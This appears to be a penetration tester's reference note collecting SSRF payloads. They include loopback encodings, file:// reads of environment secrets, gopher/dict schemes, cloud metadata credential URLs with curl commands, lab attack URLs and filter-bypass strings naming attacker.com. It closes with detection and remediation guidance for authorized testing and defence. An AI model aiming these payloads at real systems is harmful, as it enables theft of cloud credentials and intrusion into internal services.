# Server-Side Request Forgery (SSRF) Payloads

The URL collection for SSRF testing — loopback and internal address forms, alternative schemes, the three major cloud metadata services, and the filter-bypass encodings that get you past a blocklist.

> [!warning] Authorized use only
> These URLs make a server issue requests you chose, from inside its own network. Reaching cloud metadata retrieves live IAM credentials; reaching internal services touches systems that are usually unmonitored because they are "internal". Use only against systems you own or have written authorization to test, and treat any credential you retrieve as in-scope sensitive data — record that you obtained it, do not use it further without explicit permission.

---

## Overview

SSRF exists when an application takes a URL (or a hostname, or a filename that becomes a URL) from user input and fetches it server-side. The server becomes your proxy: it sits inside the network perimeter, it often has no egress filtering, and cloud platforms hand it credentials over an unauthenticated HTTP endpoint that only it can reach.

This collection is organised by *what problem each group solves*:

| Group | Solves |
|---|---|
| Localhost variants | "The filter blocks `127.0.0.1` and `localhost`." |
| File protocol | "Can I read the filesystem instead of the network?" |
| Alternative protocols | "The filter only checks for `http`/`https`." |
| Cloud metadata | "What is the highest-impact thing to point this at?" |
| Filter bypass | "The allowlist checks the hostname." |

Reach for this note once you have found a parameter that fetches a URL: `?url=`, `?img_url=`, `?redirect=`, `?feed=`, `?webhook=`, `?callback=`, PDF/thumbnail generators, "import from URL" features, webhook configuration, and any XML parser — see [[Serialization-and-Templating/XML-eXternal-entity(xxe)-injection/Payloads/Payloads|Payloads]] for reaching this same target set through XXE. For the vulnerability itself and the exploitation methodology, see [[Server-Side-Request-Forgery]].

---

## How to Use

### 1. Confirm the fetch before you aim it anywhere

Point the parameter at a host you control and watch the log. This distinguishes a real server-side fetch from a client-side redirect, and it tells you what the server sends — the `User-Agent` frequently identifies the library (`python-requests`, `curl`, `Go-http-client`, `Java`), which tells you which bypasses will work.

```bash
# Collector: prints the request line, headers and source IP.
nc -lvnp 8080
```

If the source IP in your log is the *server's* address rather than your browser's, you have SSRF.

### 2. Map the internal surface

Sweep loopback and internal ranges for open ports by watching response time and error text. A connection refused, a connection timeout, and a successful fetch usually produce three distinguishable responses — that difference is a port scanner.

```bash
# Blind port sweep through the SSRF parameter, watching response size.
ffuf -u 'http://192.0.2.45/ssrf.php?img_url=http://127.0.0.1:FUZZ' \
     -w ports.txt -mc all -ac
```

### 3. Escalate deliberately

1. Reachability — an outbound hit on your collector.
2. Internal reachability — a response, or a distinguishable error, from `127.0.0.1` or an RFC 1918 address.
3. Local file read — `file:///etc/passwd`.
4. Credential retrieval — cloud metadata.

Stop at the lowest step that satisfies the engagement's rules of engagement.

### 4. Encoding and evasion considerations

- **Blind vs in-band.** If the response body is not returned to you, everything above still works — you just read the *side effects*: response time, status code, error strings, and out-of-band hits.
- **URL parsers disagree.** The bypasses in the last section all exploit the gap between the parser that *validates* the URL and the parser that *fetches* it. When a library and a validator disagree about where the hostname ends, you win.
- **DNS is a control point you may own.** A hostname you control that resolves to `127.0.0.1` defeats any string-based check. Resolving differently on the second lookup (DNS rebinding) defeats a resolve-then-check validator.
- **Redirects.** If the fetcher follows redirects, an allowlisted external host that 302s to `169.254.169.254` bypasses the allowlist entirely. Test whether redirects are followed early — it is often the shortest path.
- **Encode for transport.** `#` must be `%23` or it becomes a fragment. `&` inside a nested URL must be `%26`. A `?` in a nested URL starts a new query string unless encoded.

---

## Localhost Variants (Bypass Filters)

The same destination written many ways. A blocklist that matches the string `127.0.0.1` and `localhost` misses every row below the first.

| Type | Payloads |
|------|----------|
| **Standard** | `http://127.0.0.1:80`<br>`http://localhost:80`<br>`https://127.0.0.1:443`<br>`https://localhost:443` |
| **IPv6** | `http://[::]:80`<br>`http://0000::1:80`<br>`http://[0:0:0:0:0:ffff:127.0.0.1]` |
| **Shortened** | `http://127.1`<br>`http://127.0.1`<br>`http://0/` |
| **Decimal** | (127.0.0.1) - `http://2130706433` <br>(octal) - `http://017700000001` |

Why the odd forms resolve:

- **Shortened dotted-quad.** `inet_aton()` accepts one, two, three or four parts and pads the missing octets, so `127.1` is `127.0.0.1` and `127.0.1` is `127.0.0.1` as well.
- **Decimal.** `2130706433` is the 32-bit integer form — confirmed as `(127 << 24) + 1`.
- **Octal.** A leading `0` marks each part as octal; `017700000001` is the same integer, verified as `oct(2130706433) == 0o17700000001`.
- **`http://0/`** resolves to `0.0.0.0`, which most stacks route to the local host.
- **IPv6.** `[::]` is the unspecified address, `[::1]` is loopback, and `[0:0:0:0:0:ffff:127.0.0.1]` is the IPv4-mapped form — a validator that only understands IPv4 text never sees a loopback address at all.

Beyond loopback, the same request reaches anything the server can:

```text
http://169.254.169.254/          # link-local — cloud metadata
http://10.0.0.0/8                # RFC 1918
http://172.16.0.0/12             # RFC 1918
http://192.168.0.0/16            # RFC 1918
http://[fd00::]/                 # IPv6 unique local
```

---

## File Protocol (Local File Disclosure)

If the fetcher is a general-purpose URL library rather than an HTTP client, `file://` turns SSRF into arbitrary file read.

```bash
file:///etc/passwd
```

```bash
file:///c:/windows/win.ini
```

```bash
file://path/to/config
```

- Double slash bypass

```bash
file:////etc/passwd
```

- Environment variables

```bash
file:///proc/self/environ
```

- Kernel info

```bash
file:///proc/version
```

Priority order once `file://` is confirmed working: `/proc/self/environ` (frequently holds database passwords and API keys injected as environment variables), `/proc/self/cmdline` (how the service was launched, including flags), the application's own config file, then `/etc/passwd` as a clean, quotable proof of arbitrary read.

The `file:////etc/passwd` four-slash form is worth its own line: some parsers treat `file://` + `/etc/passwd` as host `""` + path `/etc/passwd`, others require the extra slash. Try both.

---

## Alternative Protocols (Protocol Bypass)

When the validator checks only that the scheme is not `file`, or only that it *is* `http`. Each of these reaches a different class of internal service.

| Protocol | Example |
|----------|---------|
| **SFTP** | `sftp://attacker.com:22/` |
| **TFTP** | `tftp://198.51.100.1:69/` |
| **LDAP** | `ldap://localhost:389/` |
| **GOPHER** | `gopher://127.0.0.1:80/_GET%20/%20HTTP/1.1%0d%0aHost:%20127.0.0.1%0d%0a` |
| **DICT** | `dict://127.0.0.1:11211/` |

`gopher://` is the most powerful entry in this table and deserves the attention. Because the gopher scheme sends the path segment as raw bytes over a TCP connection, and `%0d%0a` gives you literal CRLF, you can compose *any* line-oriented protocol request — a full HTTP POST with a body, a Redis `SET` writing a cron job or an SSH key, an SMTP conversation sending mail from the server, a Memcached command. It converts read-only SSRF into arbitrary interaction with any TCP service the server can reach.

`dict://` is the reconnaissance counterpart: it is trivially readable and returns service banners, which makes it the fastest way to fingerprint what is listening on an internal port.

Where these are supported depends entirely on the fetching library — PHP's `curl` wrappers and libcurl builds support gopher and dict; most language HTTP clients support only `http`/`https`. Fingerprint the client from the `User-Agent` your collector logged in step 1 before spending time here.

---

## AWS Metadata Service (IMDSv1)

The highest-impact SSRF target on AWS. The link-local address `169.254.169.254` answers unauthenticated HTTP from the instance itself and hands out temporary IAM credentials.

```bash
http://169.254.169.254/latest/meta-data/
```

```bash
http://169.254.169.254/latest/meta-data/ami-id
```

```bash
http://169.254.169.254/latest/meta-data/hostname
```

```bash
http://169.254.169.254/latest/meta-data/public-keys/
```

```bash
http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key
```

```bash
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

```bash
http://169.254.169.254/latest/meta-data/iam/security-credentials/[ROLE]
```

```bash
http://169.254.169.254/latest/meta-data/iam/security-credentials/PhotonInstance
```

```bash
http://169.254.169.254/latest/meta-data/iam/security-credentials/s3access
```

```bash
http://169.254.169.254/latest/meta-data/iam/security-credentials/dummy
```

```bash
http://169.254.169.254/latest/dynamic/instance-identity/document
```

```bash
http://instance-data
```

Work these in order: hit `/latest/meta-data/` to confirm the service answers, then `/latest/meta-data/iam/security-credentials/` to list the attached role name, then append that role name to retrieve the credential document containing `AccessKeyId`, `SecretAccessKey` and `Token`. The `PhotonInstance`, `s3access` and `dummy` entries above are example role names — the role list endpoint gives you the real one.

`/latest/dynamic/instance-identity/document` returns the account ID, region and instance ID as JSON, which is the cheapest way to establish which account you are in without touching credentials at all — often the right proof to include in a report.

`http://instance-data` is a hostname alias that resolves to the same address on many AMIs, and it defeats filters that match on the literal IP.

**IMDSv2 requires a session token.** The v2 flow is a `PUT` to obtain a token, then a `GET` carrying it as a header:

```bash
TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")

curl -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

This is why IMDSv2 is an effective SSRF control and IMDSv1 is not: an SSRF primitive that can only issue GETs, with no control over headers, cannot obtain the token. Where the primitive *does* allow arbitrary methods and headers — a `gopher://` payload, or a proxy-style parameter that forwards your headers — IMDSv2 is still reachable.

---

## Google Cloud Metadata

```bash
http://169.254.169.254/computeMetadata/v1/
```

```bash
http://metadata.google.internal/computeMetadata/v1/
```

```bash
http://metadata/computeMetadata/v1/
```

```bash
http://metadata.google.internal/computeMetadata/v1/instance/id
```

```bash
http://metadata.google.internal/computeMetadata/v1/instance/hostname
```

```bash
http://metadata.google.internal/computeMetadata/v1/project/project-id
```

```bash
http://metadata.google.internal/computeMetadata/v1/project/numeric-project-id
```

**Requires `Metadata-Flavor: Google` header**

That header requirement is GCP's equivalent of IMDSv2's token: a plain URL-fetch SSRF cannot set it, so simple SSRF is blocked by default. It becomes exploitable when the SSRF primitive controls headers — a request-forwarding proxy parameter, a `gopher://` payload, or a CRLF injection in the URL that lets you inject the header into the outgoing request.

Note the three host forms: the IP, the `metadata.google.internal` name, and the bare `metadata` short name. Each defeats a different blocklist.

---

## Azure Instance Metadata Service (IMDS)

```bash
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

```bash
http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01
```

```bash
http://169.254.169.254/metadata/instance/network?api-version=2021-02-01
```

```bash
http://169.254.169.254/metadata/instance/network/interface/0/ipv4/ipAddress/0/publicIpAddress?api-version=2021-02-01\&format=text
```

```bash
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01\&resource=https://management.azure.com/
```

**Requires `Metadata: true` header**

The last URL is the one that matters: it returns an OAuth2 bearer token for the instance's managed identity, scoped to the `resource` you name. Swap `management.azure.com` for `vault.azure.net`, `storage.azure.com` or `graph.microsoft.com` to get a token for that service instead.

The `\&` in those lines is shell escaping for a literal `&` — drop the backslash when pasting into a browser or a proxy.

Like GCP, the `Metadata: true` header requirement means a naive URL-fetch SSRF does not reach it, and a header-controlling primitive does.

---

## Usage in ssrf.php Context

The module's lab target. `ssrf.php` takes an `img_url` parameter and fetches it server-side, which is the canonical vulnerable pattern — an "image proxy" that never validates where the image comes from.

- Test these in your ssrf.php:

```bash
http://192.0.2.45/ssrf.php?img_url=http://127.0.0.1:22
```

```bash
http://192.0.2.45/ssrf.php?img_url=file:///etc/passwd
```

```bash
http://192.0.2.45/ssrf.php?img_url=http://169.254.169.254/latest/meta-data/
```

```bash
http://192.0.2.45/ssrf.php?img_url=gopher://127.0.0.1:6379/_INFO
```

What each one demonstrates, in escalating order: the first returns the SSH banner and proves internal port reachability; the second proves the fetcher honours `file://`; the third proves cloud-credential exposure (on a cloud-hosted instance); the fourth speaks Redis's protocol through gopher and returns the `INFO` output, proving arbitrary internal TCP interaction.

> [!note]
> `192.0.2.45` is the lab host address from the course build. Substitute your own lab address.

---

## Filter Bypass Techniques

Each of these exploits a disagreement between the validating parser and the fetching parser.

- URL encoding

```bash
%68%74%74%70://127.0.0.1
```

- @ bypass

```bash
http://expected.com@127.0.0.1
```

- Fragment bypass

```bash
http://127.0.0.1\#expected.com
```

- Case variations

```text
Http://127.0.0.1
```

```text
hTTp://localhost
```

How each one works:

| Bypass | Mechanism |
|---|---|
| **URL encoding** | The validator sees a scheme it does not recognise and passes the string through; the fetcher decodes `%68%74%74%70` to `http` and connects. Double-encoding (`%2568%2574...`) defeats a validator that decodes once. |
| **`@` userinfo** | Everything before `@` is credentials, not a host. A validator doing "does the URL contain `expected.com`?" or a naive left-to-right hostname extraction reads `expected.com`; the fetcher connects to `127.0.0.1`. |
| **Fragment** | `#` ends the URL. A validator that looks for `expected.com` anywhere in the string is satisfied; the fetcher discards everything from `#` onward and connects to `127.0.0.1`. Send it URL-encoded as `%23`. |
| **Case** | Scheme and hostname are case-insensitive to the resolver and case-sensitive to a naive string comparison. |

Further variants worth trying against a stubborn validator:

```text
http://expected.com.attacker.com/          # suffix match bypass — the check is "starts with expected.com"
http://attacker.com/expected.com           # substring match bypass
http://127.0.0.1%00.expected.com           # null byte truncation
http://127。0。0。1                          # ideographic full stop — normalised to "." by some resolvers
http://ⓔⓧⓐⓜⓟⓛⓔ.com                        # Unicode normalisation into an allowlisted name
http://spoofed.host/redirect               # allowlisted host that 302s to 169.254.169.254
```

The last one is the most reliable and the most commonly missed: if the fetcher follows redirects, the allowlist only ever validates the *first* hop.

---

## Detection

What SSRF exploitation looks like from the defensive side:

- **Outbound connections from an application tier to link-local space.** Any request to `169.254.169.254` or `fd00:ec2::254` from a workload that has no operational reason to read metadata during request handling. This is the single highest-value alert in the list — near-zero false positives once you exclude the agent processes that legitimately poll it.
- **Application server connecting to internal addresses it never normally touches.** Baseline the egress graph per service; a web front end suddenly opening TCP 22, 6379, 11211 or 3306 to a loopback or RFC 1918 address is the port-scan phase.
- **URL parameters containing addresses.** `url=`, `img_url=`, `redirect=`, `feed=`, `webhook=` parameters whose value contains an IP literal, a decimal or octal integer host, `localhost`, `[::1]`, `file://`, `gopher://`, or `dict://`. Log the raw parameter value, not just the route.
- **Non-HTTP schemes in a URL parameter** are essentially always malicious in an application that fetches images or feeds.
- **`@` and `#` inside a URL parameter** — the userinfo and fragment bypasses. Legitimate image URLs rarely contain either.
- **Sequential-port timing patterns.** Many requests to one endpoint, differing only in a port number, with response times clustering into two groups (fast refusal vs slow timeout). The timing bimodality is the fingerprint of a blind port scan even when the payloads are obfuscated.
- **IMDS access followed by unusual API activity.** Correlate metadata reads with CloudTrail / Cloud Audit Logs: a role's credentials being used from an IP outside the VPC, shortly after an SSRF-shaped request, is a confirmed credential theft. Alerting on "instance role used from a non-instance source IP" catches the exploitation even when the SSRF itself was missed.
- **DNS.** Resolution of `metadata.google.internal`, `instance-data`, or an external domain that answers with `127.0.0.1` — DNS logs catch rebinding attempts and out-of-band callbacks that egress filtering alone would hide.

---

## Remediation

The class fails when the application no longer lets user input decide the destination. In priority order:

1. **Do not take a URL from the user.** Where the feature allows it, accept an identifier and map it server-side to a URL from a fixed table. This eliminates the vulnerability rather than filtering it, and every payload above becomes irrelevant.
2. **Allowlist, never blocklist.** Validate the destination against an explicit list of permitted hosts, and validate the scheme against an explicit list of permitted schemes (`https` only, in almost every case). The entire "Filter Bypass" section above exists because blocklists are defeated by encoding; an allowlist of exact hostnames is not.
3. **Resolve first, then validate the resolved IP, then connect to that IP.** Parse the URL, resolve the hostname, reject any address in loopback, link-local (`169.254.0.0/16`, `fe80::/10`), RFC 1918, CGNAT (`100.64.0.0/10`), multicast, or the unspecified address — and then connect to the address you already validated, not by re-resolving the name. Re-resolving is the DNS-rebinding hole.
4. **Do not follow redirects.** Or, if you must, re-run the full validation on every hop. An unvalidated redirect chain defeats controls 2 and 3 completely.
5. **Enforce IMDSv2 with `HttpTokens: required` and set `HttpPutResponseHopLimit` to 1.** This is the specific, high-leverage cloud control: it makes credential theft require a header-controlling primitive rather than a plain URL fetch, and the hop limit stops a containerised workload from reaching the host's IMDS. Do the equivalent on GCP and Azure by relying on their required metadata headers and not disabling them.
6. **Egress-filter the application tier.** Default-deny outbound, allow only the destinations the service actually needs. This turns a working SSRF into a blocked connection and generates the alert in the Detection section. Explicitly block `169.254.169.254` at the host firewall on any workload that does not need it.
7. **Fetch through a dedicated, isolated egress proxy** that performs validation 2–4 in one audited place, runs in a network segment with no internal reachability, and logs every destination. This centralises the control instead of scattering it through every feature that fetches a URL.
8. **Return nothing useful.** Do not reflect the fetched response body, the status code, or the error text. Normalise timing where practical. This does not fix the bug but it removes the read channel that turns blind SSRF into data disclosure.
9. **Give the workload no credentials worth stealing.** Least-privilege instance roles, short credential lifetimes, and no secrets in environment variables (which `file:///proc/self/environ` reads in one request).

---

## References

- OWASP Server Side Request Forgery Prevention Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html>
- PortSwigger Web Security Academy — Server-side request forgery (SSRF) — <https://portswigger.net/web-security/ssrf>
- AWS — Use IMDSv2 — <https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html>
- Google Cloud — Access VM metadata — <https://cloud.google.com/compute/docs/metadata/overview>
- Azure — Instance Metadata Service — <https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service>
- CWE-918: Server-Side Request Forgery (SSRF) — <https://cwe.mitre.org/data/definitions/918.html>
- OWASP Top 10 — A10:2021 Server-Side Request Forgery — <https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/>

---

## Related
- [[Server-Side-Request-Forgery]] — the parent technique, methodology and vulnerable-code analysis.
- [[Routing-Based-SSRF]] — reaching internal hosts through the `Host` header instead of a URL parameter.
- [[SSRF-via-Flawed-Request-Parsing]] — front-end/back-end parsing disagreements as an SSRF primitive.
- [[HTTP-Host-Header-Attacks]] — the wider host-header attack class these two belong to.
- [[XML-eXternal-entity(XXE)-Injection]] — XML parsers as an SSRF primitive.
- [[Lab-Exploiting-XXE-to-perform-SSRF-attacks]] — worked lab aiming an XXE entity at these targets.
- [[Serialization-and-Templating/XML-eXternal-entity(xxe)-injection/Payloads/Payloads|Payloads]] — the XXE payload collection, including the SSRF entity form.
- [[Generic-Payloads]] — metacharacter probes for finding the injectable parameter first.
